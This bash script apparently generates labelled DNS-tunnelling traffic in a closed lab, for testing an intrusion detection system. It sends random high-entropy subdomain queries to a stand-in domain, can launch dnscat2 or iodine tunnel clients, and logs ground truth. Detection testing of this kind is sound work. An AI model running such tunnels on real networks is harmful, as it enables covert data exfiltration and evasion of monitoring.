#!/usr/bin/env bash
# Attack script: UC2 - DNS Tunneling (run on VM6 10.0.2.21)
# Modes:
#   sim (default): sends high-entropy, long-subdomain TXT/A DNS queries to tun.evil-lab.test via VM4_RESOLVER_IP (10.0.2.10)
#   dnscat2: runs dnscat2 client if installed (requires dnscat server on VM1)
#   iodine: runs iodine client if installed (requires iodined server on VM1)
# Optional flag:
#   --direct-dns: also sends direct UDP/53 queries to VM1_IP (10.0.0.10) bypassing VM4_RESOLVER_IP (triggers UC2 spec rule)
#
# Usage:
#   bash attacks/uc2/run_uc2_dnstunnel.sh [--mode sim|dnscat2|iodine] [--count N] [--domain DOM] [--direct-dns] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

MODE="sim"
COUNT=25
TUN_DOMAIN="tun.evil-lab.test"
DIRECT_DNS=0
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --mode) MODE="${2:-sim}"; shift 2 ;;
    --count) COUNT="${2:-25}"; shift 2 ;;
    --domain) TUN_DOMAIN="${2:-tun.evil-lab.test}"; shift 2 ;;
    --direct-dns) DIRECT_DNS=1; shift ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help)
      echo "Usage: $0 [--mode sim|dnscat2|iodine] [--count N] [--domain DOM] [--direct-dns] [--gt-file PATH]"
      exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

gen_high_entropy_label() {
  # Generates a 52-char base32/alphanumeric high-entropy payload label
  if command -v python3 >/dev/null 2>&1; then
    python3 -c 'import os, base64; print(base64.b32encode(os.urandom(32)).decode().rstrip("=").lower()[:52])'
  else
    head -c 26 /dev/urandom | od -An -tx1 | tr -d ' \n'
  fi
}

EPISODE_ID="ep-uc2-dnstunnel-${MODE}-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "[UC2 DNS Tunnel] episode=$EPISODE_ID mode=$MODE domain=$TUN_DOMAIN resolver=$VM4_RESOLVER_IP count=$COUNT"

case "$MODE" in
  sim)
    for ((i = 1; i <= COUNT; i++)); do
      lbl1="$(gen_high_entropy_label)"
      lbl2="$(gen_high_entropy_label | cut -c1-24)"
      fqdn="${lbl1}.${lbl2}.${TUN_DOMAIN}"
      qtype="TXT"
      (( i % 5 == 0 )) && qtype="A"
      dig +time=2 +tries=1 @"$VM4_RESOLVER_IP" "$fqdn" "$qtype" >/dev/null 2>&1 || true
      sleep 0.2
    done
    ;;
  dnscat2)
    command -v dnscat >/dev/null 2>&1 || die "dnscat not installed (use --mode sim)"
    timeout 20 dnscat --dns "server=${VM4_RESOLVER_IP},port=53" "$TUN_DOMAIN" >/dev/null 2>&1 || true
    ;;
  iodine)
    command -v iodine >/dev/null 2>&1 || die "iodine not installed (use --mode sim)"
    timeout 20 iodine -f "$VM4_RESOLVER_IP" "dnscat.lab.test" >/dev/null 2>&1 || true
    ;;
  *)
    die "Invalid mode: $MODE (use sim, dnscat2, or iodine)"
    ;;
esac

if [[ "$DIRECT_DNS" -eq 1 ]]; then
  log "[UC2 Direct DNS Spec] querying external $VM1_IP:53 directly (bypassing $VM4_RESOLVER_IP)"
  for ((i = 1; i <= 5; i++)); do
    lbl="$(gen_high_entropy_label | cut -c1-32)"
    dig +time=1 +tries=1 @"$VM1_IP" "${lbl}.${TUN_DOMAIN}" TXT >/dev/null 2>&1 || true
  done
fi

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"uc2","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"uc2_dns_tunnel_%s_%s_queries"}\n' \
  "$EPISODE_ID" "$START_TIME" "$END_TIME" "$VM6_IP" "$VM4_RESOLVER_IP" "$MODE" "$COUNT" >> "$GT_FILE"
log "[UC2 DNS Tunnel] done; ground_truth appended to $GT_FILE"
